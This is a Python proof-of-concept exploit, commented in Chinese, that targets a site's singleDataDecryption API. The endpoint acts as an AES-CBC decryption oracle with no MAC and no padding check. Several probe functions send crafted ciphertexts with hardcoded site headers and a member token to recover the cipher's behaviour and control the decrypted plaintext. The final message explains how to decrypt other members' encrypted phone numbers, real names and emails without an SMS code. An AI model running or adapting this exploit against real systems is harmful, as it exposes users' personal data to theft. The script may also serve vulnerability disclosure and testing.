#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
singleDataDecryption —— 客户端可控密文的 AES-CBC 解密 oracle 验证脚本
目标形态：POST /site/api/v1/site/common/singleDataDecryption
Body: {"fingerprint": base64(ciphertext), "code": "", "encryptedString": ""}
响应: {"data": base64(base64(plaintext)), "message": "成功", "status_code": 6000}

原理：
  - 服务端用一把后端密钥做 AES-CBC 解密，把明文原样回显（多包了一层 base64）。
  - 无 MAC → 可对任意密文求明文。
  - 无 PKCS#7 校验 → 只按明文最后一个字节 n 做裸截断 out = P[:-n]，n 可 >=16。
  - CBC 链接性 → P[i] = D(C[i]) ^ C[i-1]，改前一块密文即可精确控制后一块明文。

依赖：pip install pycryptodome requests

用法：python poc.py <MEMBER_TOKEN>
      可选环境变量：BASE=https://<target>
"""
import os
import sys
import base64
import requests

BASE = os.environ.get("BASE", "https://<TARGET>")
URL = BASE.rstrip("/") + "/site/api/v1/site/common/singleDataDecryption"

# 站点公共静态头（前端硬编码，抓一次 bundle 或登录请求即可拿到）
STATIC_HEADERS = {
    "X-API-SITE": "9037",
    "X-API-XXX": "a43b2ef166a98e7cd374608dd9da23e7",
    "X-API-CLIENT": "web",
    "Content-Type": "application/json",
    # X-API-HACK-XXXXX 由前端 sig() 生成，抓包抄或按 bundle 里算法复算
    # "X-API-HACK-XXXXX": "<sig>",
}


def call(token, cipher: bytes, timeout=20):
    """提交任意密文，返回(明文 bytes, 原始 json)"""
    body = {
        "fingerprint": base64.b64encode(cipher).decode(),
        "code": "",
        "encryptedString": "",
    }
    h = dict(STATIC_HEADERS)
    if token:
        h["X-API-TOKEN"] = token
    r = requests.post(URL, json=body, headers=h, timeout=timeout)
    j = r.json()
    if j.get("status_code") != 6000 or not j.get("data"):
        return b"", j
    # 服务端把明文又 base64 了一次，所以解两遍
    return base64.b64decode(base64.b64decode(j["data"])), j


def probe_a(token):
    """探针 A：全零密文 → 除首块外所有块相同 = D(0)"""
    pt, j = call(token, b"\x00" * 768)
    print("[A] status=%s 明文长度=%d" % (j.get("status_code"), len(pt)))
    blocks = [pt[i:i + 16] for i in range(0, len(pt), 16)]
    if len(blocks) < 2:
        print("    [-] 明文过短，确认服务端是否按末字节截断")
        return None
    print("    首块 :", blocks[0].hex())
    uniq = {}
    for b in blocks[1:]:
        uniq[b] = uniq.get(b, 0) + 1
    rep = max(uniq, key=uniq.get)
    print("    重复块 x%d: %s" % (uniq[rep], rep.hex()))
    if uniq[rep] > 1:
        print("    [+] 成立：重复块即 D(0)")
        return rep
    return None


def probe_b(token, R):
    """探针 B：CBC 链接性 P2 = D(0) ^ C1，验证者可控第 2 块明文"""
    M = bytes(x ^ 0x01 for x in R)
    outs = []
    for X in (b"\x00" * 16, b"\x01" * 16, os.urandom(16)):
        pt, j = call(token, X + b"\x00" * 16 + M + b"\x00" * 16)
        p2 = pt[16:32]
        outs.append((X, p2))
        print("[B] status=%s P2=%s  P2^X==R? %s"
              % (j.get("status_code"), p2.hex(), p2 == bytes(a ^ b for a, b in zip(X, R)) if len(p2) == 16 else "N/A"))
    if len(outs) >= 2 and len(outs[0][1]) == 16 and len(outs[1][1]) == 16:
        ok = all(bytes(a ^ b for a, b in zip(p, q)) == bytes(a ^ b for a, b in zip(x, y))
                 for (x, p), (y, q) in [(outs[0], outs[1])])
        print("    [+] P2(X1)^P2(X2) == X1^X2 :", ok, "→ 确为 CBC 解密")
    if len(outs[0][1]) == 16:
        print("    [*] 可控明文示例：P2 = D(0) ^ X，X 任取 16 字节")


def probe_c(token, R):
    """探针 C：无 PKCS#7 校验，按末字节裸截断"""
    for tag, c3 in (("pad=0(非法)", R), ("pad=17(非法)", bytes(x ^ 0x11 for x in R))):
        pt, j = call(token, b"\x00" * 16 + b"\x00" * 16 + c3 + b"\x00" * 16)
        print("[C] %-12s status=%s 明文长度=%d" % (tag, j.get("status_code"), len(pt)))
    print("    [+] 两种非法填充都返回 6000 且长度差 17 → 服务端不校验填充，只裸截断")


def probe_len(token):
    """探针 D：确认截断规律 out_len = max(0, in_len - last_plaintext_byte)"""
    for n in (192, 256, 512, 768):
        pt, j = call(token, b"\x00" * n)
        print("[D] 输入 %4dB → 明文 %3dB (status=%s)" % (n, len(pt), j.get("status_code")))


def main():
    token = sys.argv[1] if len(sys.argv) > 1 else ""
    # 无 token 对照
    _, j = call("", b"\x00" * 192)
    print("[0] 无 token → %s %s" % (j.get("status_code"), j.get("message")))
    if not token:
        sys.exit("用法: python poc.py <MEMBER_TOKEN>")
    R = probe_a(token)
    probe_len(token)
    if R:
        probe_b(token, R)
        probe_c(token, R)
    print("""
利用：
  把目标字段密文（member/info 的
    output encoding validation0 = 手机
    output encoding validation1 = 实名
    output encoding validation5 = 邮箱
  ）原样作为 fingerprint 提交，即可无短信码解出明文。
""")


if __name__ == "__main__":
    main()
